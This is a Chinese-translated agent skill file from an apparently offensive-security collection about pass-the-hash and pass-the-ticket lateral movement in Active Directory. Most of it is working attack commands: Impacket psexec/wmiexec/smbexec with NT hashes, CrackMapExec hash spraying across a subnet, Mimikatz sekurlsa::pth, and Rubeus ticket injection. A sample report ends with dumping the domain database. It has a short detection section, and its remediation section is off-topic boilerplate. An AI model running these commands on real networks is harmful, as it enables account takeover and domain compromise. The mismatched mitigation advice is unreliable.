---
name: pass-the-hash-and-ticket
title: 哈希传递（PtH）与票据传递（PtT）
description: 使用凭据材料（NTLM 哈希与 Kerberos 票据）而非明文密码，在 Active Directory 环境中执行横向移动。在开展红队行动或内网渗透测试时使用本技能，以扩展访问权限、绕过认证门户，并在不依赖可破解密码的情况下实现域控接管。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [active-directory, pass-the-hash, pass-the-ticket, lateral-movement, mimikatz, impacket, kerberos, ntlm, red-team]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/lateral-movement/pass-the-hash-and-ticket/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# 哈希传递（PtH）与票据传递（PtT）

## 使用场景
- 在已攻陷的 Windows 工作站上成功转储凭据（SAM、LSASS）之后。
- 在尝试在没有明文凭据的情况下横向移动到域控制器或高价值服务器时。
- 在利用已失陷的 NTLM 哈希或 Kerberos TGT/TGS 票据开展红队项目期间。
- 在 Cobalt Strike 或 Empire 等工具中构建自动化横向移动链时。


## 前置条件
- 目标环境的授权范围与测试规则（rules of engagement）
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：哈希传递（PtH）概述

```bash
# 概念：Windows NTLM 认证不会在网络上传输明文密码。
# 它使用 NT 哈希。如果我们拥有 NT 哈希，就可以直接以该用户身份认证到服务
# （SMB、WMI、WinRM），而无需任何明文密码。

# 所需：受害者的 NT 哈希（例如来自 Mimikatz sekurlsa::logonpasswords 或 secretsdump.py）
# 格式：LM_HASH:NT_HASH（LM 哈希通常为空/通用值，例如 aad3b435b51404eeaad3b435b51404ee）
# NT 哈希示例：8846f7eaee8fb117ad06bdd830b7586c
```

### 阶段 2：哈希传递执行（Linux/Impacket）

```bash
# 从路由进入网络的攻击者 Linux 机器上，Impacket 是首选工具。

HASH="aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c"
TARGET="10.10.10.20"
USER="Administrator"

# 1. Psexec.py（需要 SMB 访问权限，会写入服务 Payload — 动静大但有效）
impacket-psexec -hashes $HASH $USER@$TARGET

# 2. Wmiexec.py（利用 WMI，隐蔽性高得多，不落服务二进制文件）
impacket-wmiexec -hashes $HASH $USER@$TARGET

# 3. Smbexec.py（使用原生 SMB，创建临时服务）
impacket-smbexec -hashes $HASH $USER@$TARGET

# 4. CrackMapExec（在整个子网中喷射该哈希，查看该用户在哪些位置拥有管理员权限）
crackmapexec smb 10.10.10.0/24 -u $USER -H $HASH --local-auth
```

### 阶段 3：哈希传递执行（Windows/原生）

```powershell
# 从一台已攻陷的 Windows 主机移动到另一台 Windows 主机。

# 1. 使用 Mimikatz 生成一个新的 CMD 提示符，运行在失陷哈希的安全上下文中。
mimikatz # sekurlsa::pth /user:Administrator /domain:CORP.LOCAL /ntlm:8846f7eaee8fb117ad06bdd830b7586c /run:cmd.exe

# 新的 CMD 窗口会打开。如果你输入 'whoami'，它可能仍显示你原来的用户，
# 但网络认证将以 Administrator 身份进行！

# 测试它：
dir \\dc01.corp.local\C$
```

### 阶段 4：票据传递（PtT）概述

```bash
# 概念：Kerberos 是默认的 AD 认证协议。
# 如果我们转储到有效的 Kerberos TGT（票据授予票据）或 TGS（服务票据）
# （.kirbi 或 .ccache 格式），就可以将其注入到我们的会话内存中以冒充该用户。
# PtT 比 PtH 隐蔽得多。

# 提取：
# Windows（Rubeus）：Rubeus.exe dump /nowrap
# Linux（Impacket/secretsdump）
```

### 阶段 5：票据传递执行（Windows/Rubeus）

```powershell
# 1. 我们已从高权限用户处转储到一张票据（base64 或 .kirbi 格式）。

# 2. 使用 Rubeus 将票据注入到当前会话内存中
Rubeus.exe ptt /ticket:base64_string_here_or_file.kirbi

# 3. 验证票据已在内存中
klist

# 4. 访问目标网络资源，Kerberos 将透明地为我们完成认证
dir \\dc01.corp.local\C$
```

### 阶段 6：票据传递执行（Linux/Impacket）

```bash
# 我们拥有一个 .ccache 文件（或将 .kirbi 转换成了 .ccache）

# 1. 设置 KRB5CCNAME 环境变量指向该票据
export KRB5CCNAME=/path/to/ticket.ccache

# 2. 使用带 `-k`（使用 Kerberos）与 `-no-pass` 标志的 Impacket 工具。
impacket-wmiexec -k -no-pass dc01.corp.local
```

## 🔵 蓝队检测与防御
- **KB2871997 / LSA 保护**：启用 LSA 保护（RunAsPPL），阻止 Mimikatz 从 LSASS 内存中转储哈希与票据。
- **禁用 NTLM**：如果网络支持，完全禁用 NTLM，强制网络使用 Kerberos，从而缓解经典的哈希传递攻击。
- **特权访问工作站（PAW）**：域管理员只应登录高度安全的 PAW。如果管理员登录到一台已失陷的标准工作站，其哈希/票据就会留在内存中供攻击者窃取。分层管理模式可防止这一点。
- **事件日志**：监控 Windows 事件告警。PtH 通常会触发事件 ID 4624（登录类型 9 — `NewCredentials`）。PtT 会触发异常的 Kerberos 票据请求（事件 ID 4769）。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| NT 哈希 | Windows 密码在 NTLM 认证中使用的密码学表示 |
| Kerberos | 基于安全签发票据的默认 Active Directory 认证协议 |
| TGT | 票据授予票据（Ticket Granting Ticket）；证明身份的主要 Kerberos 票据。可用于请求任何资源 |
| LSASS | 本地安全认证子系统服务；为单点登录而在内存中存储凭据 |
| 冒充（Impersonation） | 在不知道对方明文安全密码的情况下伪造数字身份 |

## 输出格式
```
横向移动执行报告
=================================
源节点：Workstation-05（10.10.10.55）
目标节点：DC-01（10.10.10.2）
执行方式：哈希传递（Impacket-WMIexec）

失陷身份：CORP\Svc_Backup
NTLM 哈希：FDB8DEB2D6...

操作日志：
1. 使用 Svc_Backup 哈希对 DC-01 执行 wmiexec。
2. 通过 NTLMv2 成功认证。
3. 在域控制器上建立半交互式 shell。
4. 执行 Payload 导出 ntds.dit（域数据库）。

OPSEC 状态：中等。WMIexec 会创建事件 ID 4624 登录类型 3，但与 PsExec 相比，绕过了噪音较大的服务创建。
```

## 🛡️ 修复与缓解策略
- **输入校验：** 对所有输入进行净化并严格类型检查。
- **最小权限：** 约束组件执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- MITRE ATT&CK：[Pass the Hash (T1550.002)](https://attack.mitre.org/techniques/T1550/002/)
- MITRE ATT&CK：[Pass the Ticket (T1550.003)](https://attack.mitre.org/techniques/T1550/003/)
- SpecterOps：[Rubeus Documentation](https://github.com/GhostPack/Rubeus)
- SecureAuth：[Impacket Documentation](https://github.com/fortra/impacket)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/lateral-movement/pass-the-hash-and-ticket/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
